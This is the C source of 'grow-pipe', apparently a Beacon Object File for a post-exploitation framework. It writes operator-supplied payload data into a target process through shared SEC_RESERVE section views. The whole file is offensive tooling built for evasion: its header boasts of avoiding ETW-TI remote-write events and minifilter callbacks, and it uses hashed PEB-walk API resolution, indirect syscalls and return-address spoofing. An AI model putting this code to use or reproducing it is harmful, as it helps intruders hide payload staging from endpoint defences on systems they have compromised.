/*
 * grow-pipe -- Covert cross-process data transfer via SEC_RESERVE
 *              section commit propagation.
 *
 * Novel primitive chain:
 *
 *   Creates a pagefile-backed section with SEC_RESERVE (zero initial
 *   commit charge), maps ViewShare views into both the local and target
 *   process, then commits pages locally with NtAllocateVirtualMemory
 *   MEM_COMMIT.  Committed pages propagate automatically to the
 *   target's view -- an undocumented cross-process behavior of
 *   SEC_RESERVE sections on Windows 10/11.  Data written to the local
 *   view is immediately readable from the target's view through shared
 *   physical pages.
 *
 *   This achieves cross-process data transfer without:
 *   - NtWriteVirtualMemory  (no WRITEVM_REMOTE ETW-TI event)
 *   - NtAllocateVirtualMemory remote  (no ALLOCVM_REMOTE ETW-TI event)
 *   - NtWriteFile  (no IRP_MJ_WRITE, no minifilter callbacks)
 *   - Named pipes / sockets  (no network or pipe events)
 *
 * All NT APIs resolved via PEB walk + DJB2 hash (zero string residue).
 * All syscalls dispatched via Hell's Hall SSN resolution + indirect
 * syscall gadget in ntdll.  Return-address spoofing on all calls.
 *
 * Args (operator):
 *   1. int:    target PID
 *   2. binary: payload data to transfer
 *
 * Output: target view base address (hex) + bytes transferred.
 * The receiver reads from that address in its own address space.
 *
 * x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * NT structures (avoid winternl.h dependency)
 * ====================================================================== */

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} BOF_USTR;

typedef struct {
    ULONG     Length;
    HANDLE    RootDirectory;
    BOF_USTR *ObjectName;
    ULONG     Attributes;
    PVOID     SecurityDescriptor;
    PVOID     SecurityQualityOfService;
} BOF_OA;

typedef struct {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} BOF_CID;

/* ======================================================================
 * Constants
 * ====================================================================== */

#ifndef SEC_RESERVE
#define SEC_RESERVE  0x10000000u
#endif

#ifndef MEM_COMMIT
#define MEM_COMMIT   0x00001000u
#endif

#define BOF_PAGE_SZ  0x1000u     /* 4KB page size               */
#define BOF_ALLOC_G  0x10000u    /* 64KB allocation granularity  */

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * Additional DJB2 hash constants (APIs not already in resolve.h)
 * ====================================================================== */

#define H_NtAllocateVirtualMemory   0x6793c34cu
#define H_NtOpenProcess             0x5003c058u

/* Non-zero init -- stability.  Volatile for cli4bofs EAX zeroing. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers (no CRT dependency)
 * ====================================================================== */

/* Byte-by-byte copy -- prevents compiler from emitting memcpy call. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* Byte-by-byte zero fill. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* Round up to next multiple of align (must be power of 2). */
static SIZE_T round_up(SIZE_T val, SIZE_T align)
{
    return (val + align - 1) & ~(align - 1);
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    /* ---- Local variables -------------------------------------------- */
    datap       parser;
    int         targetPid  = 0;
    char       *payload    = NULL;
    int         payloadLen = 0;

    PVOID       ntdll      = NULL;

    /* Syscall entries */
    SC_ENTRY    sc_cs;     /* NtCreateSection            */
    SC_ENTRY    sc_mv;     /* NtMapViewOfSection          */
    SC_ENTRY    sc_uv;     /* NtUnmapViewOfSection        */
    SC_ENTRY    sc_av;     /* NtAllocateVirtualMemory     */
    SC_ENTRY    sc_op;     /* NtOpenProcess               */
    SC_ENTRY    sc_cl;     /* NtClose                     */

    HANDLE      hSec       = NULL;
    HANDLE      hProc      = NULL;
    PVOID       localView  = NULL;
    PVOID       remoteView = NULL;
    SIZE_T      viewSz     = 0;
    SIZE_T      secMax;
    SIZE_T      commitSz;
    LARGE_INTEGER secSz;
    BOF_OA      oa;
    BOF_CID     cid;
    NTSTATUS    st;

    /* ---- Null-args guard (COFFLoader passes go(NULL,0) w/o args) ---- */
    if (!args || len < 8) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    /* ---- Parse operator arguments ---------------------------------- */
    BeaconDataParse(&parser, args, len);
    targetPid  = BeaconDataInt(&parser);
    payload    = BeaconDataExtract(&parser, &payloadLen);

    if (targetPid <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "bad pid");
        g_init = 0; return;
    }
    if (!payload || payloadLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "no data");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---------------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "resolve failed");
        g_init = 0; return;
    }

    /* ---- NT API resolution (SSN + function address) ---------------- */
    if (!sc_resolve(ntdll, H_NtCreateSection,           &sc_cs) ||
        !sc_resolve(ntdll, H_NtMapViewOfSection,        &sc_mv) ||
        !sc_resolve(ntdll, H_NtUnmapViewOfSection,      &sc_uv) ||
        !sc_resolve(ntdll, H_NtAllocateVirtualMemory,   &sc_av) ||
        !sc_resolve(ntdll, H_NtOpenProcess,             &sc_op) ||
        !sc_resolve(ntdll, H_NtClose,                   &sc_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "NT resolve failed");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget + return-address spoof ------------ */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget failed");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ---- Compute sizes --------------------------------------------- */
    commitSz = round_up((SIZE_T)payloadLen, BOF_PAGE_SZ);
    secMax   = round_up(commitSz, BOF_ALLOC_G);
    if (secMax < BOF_ALLOC_G) secMax = BOF_ALLOC_G;

    /* ================================================================
     * Step 1: NtCreateSection -- SEC_RESERVE, pagefile-backed.
     *
     * FileHandle = NULL -> pagefile-backed.  SEC_RESERVE defers page
     * commit until NtAllocateVirtualMemory(MEM_COMMIT) on the view.
     * Zero initial commit charge.
     * ================================================================ */
    secSz.QuadPart = (LONGLONG)secMax;
    st = ISYSCALL7(&sc_cs,
        &hSec,
        0x0004u | 0x0002u,                 /* SECTION_MAP_READ|WRITE */
        NULL,                               /* ObjectAttributes       */
        &secSz,
        PAGE_READWRITE,
        SEC_RESERVE,
        NULL);                              /* FileHandle = NULL      */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
        g_init = 0; return;
    }

    /* ================================================================
     * Step 2: Map view in current process.
     *
     * Entire view is MEM_RESERVE, type MEM_MAPPED (0x40000).
     * CommitSize = 0 -> no initial commit.
     * AllocationType = 0 (not MEM_RESERVE -- validated requirement).
     * ================================================================ */
    localView = NULL;
    viewSz    = secMax;
    st = ISYSCALL10(&sc_mv,
        hSec,
        (HANDLE)(LONG_PTR)-1,               /* NtCurrentProcess       */
        &localView,
        0,                                  /* ZeroBits               */
        0,                                  /* CommitSize             */
        NULL,                               /* SectionOffset          */
        &viewSz,
        1,                                  /* ViewShare              */
        0,                                  /* AllocationType         */
        PAGE_READWRITE);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 3: Open target process.
     *
     * PROCESS_VM_OPERATION (0x0008) is the minimum access mask for
     * NtMapViewOfSection and NtUnmapViewOfSection on a remote process.
     * No PROCESS_VM_WRITE requested -- handle does not grant write.
     * ================================================================ */
    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    bof_zero((volatile BYTE *)&cid, sizeof(cid));
    cid.UniqueProcess = (HANDLE)(ULONG_PTR)targetPid;

    st = ISYSCALL4(&sc_op,
        &hProc,
        0x0008u,                            /* PROCESS_VM_OPERATION   */
        &oa,
        &cid);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e3: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 4: Map view into target process.
     *
     * ETW-TI MapViewRemote fires but has lower monitoring priority
     * than ALLOCVM_REMOTE or WRITEVM_REMOTE.  This is the ONLY
     * remote-process operation in the entire transfer.
     * ================================================================ */
    remoteView = NULL;
    viewSz     = secMax;
    st = ISYSCALL10(&sc_mv,
        hSec,
        hProc,                              /* Target process         */
        &remoteView,
        0,                                  /* ZeroBits               */
        0,                                  /* CommitSize             */
        NULL,                               /* SectionOffset          */
        &viewSz,
        1,                                  /* ViewShare              */
        0,                                  /* AllocationType         */
        PAGE_READWRITE);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e4: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 5: Commit pages in local view.
     *
     * NtAllocateVirtualMemory(NtCurrentProcess(), MEM_COMMIT) on our
     * own mapped view.  This is a LOCAL operation -- no ALLOCVM_REMOTE
     * ETW-TI event fires.
     *
     * UNDOCUMENTED BEHAVIOR: committed pages automatically propagate
     * to the target's ViewShare mapping.  The target sees MEM_COMMIT
     * state and can read the data without calling
     * NtAllocateVirtualMemory itself.
     * Confirmed on Windows 11 Pro 10.0.26300.
     * ================================================================ */
    {
        PVOID  commitBase = localView;
        SIZE_T commitSize = commitSz;
        st = ISYSCALL6(&sc_av,
            (HANDLE)(LONG_PTR)-1,           /* NtCurrentProcess       */
            &commitBase,
            0,                              /* ZeroBits               */
            &commitSize,
            MEM_COMMIT,
            PAGE_READWRITE);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e5: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }
    }

    /* ================================================================
     * Step 6: Write data to local view.
     *
     * Pure memory operation within our own address space.
     * No NtWriteVirtualMemory, no IRPs, no ETW-TI events.
     * Data is immediately visible in the target's view through
     * shared physical pages (immediate cache coherence).
     * ================================================================ */
    bof_cpy((volatile BYTE *)localView, (const BYTE *)payload,
            (SIZE_T)payloadLen);

    /* ---- Success --------------------------------------------------- */
    BeaconPrintf(CALLBACK_OUTPUT, "OK 0x%p %d", remoteView, payloadLen);

    /* Unmap local view, close handles.
     * Remote view stays mapped -- receiver reads from remoteView.
     * Kernel section object survives via the remote mapping refcount. */
    ISYSCALL2(&sc_uv, (HANDLE)(LONG_PTR)-1, localView);
    localView = NULL;
    ISYSCALL1(&sc_cl, hProc);
    hProc = NULL;
    ISYSCALL1(&sc_cl, hSec);
    hSec = NULL;
    g_init = 0;
    return;

    /* ---- Error cleanup --------------------------------------------- */
cleanup:
    /* Unmap remote view before closing process handle. */
    if (remoteView && hProc)
        ISYSCALL2(&sc_uv, hProc, remoteView);
    if (localView)
        ISYSCALL2(&sc_uv, (HANDLE)(LONG_PTR)-1, localView);
    if (hProc)
        ISYSCALL1(&sc_cl, hProc);
    if (hSec)
        ISYSCALL1(&sc_cl, hSec);
    g_init = 0;

#endif /* _WIN64 */
}
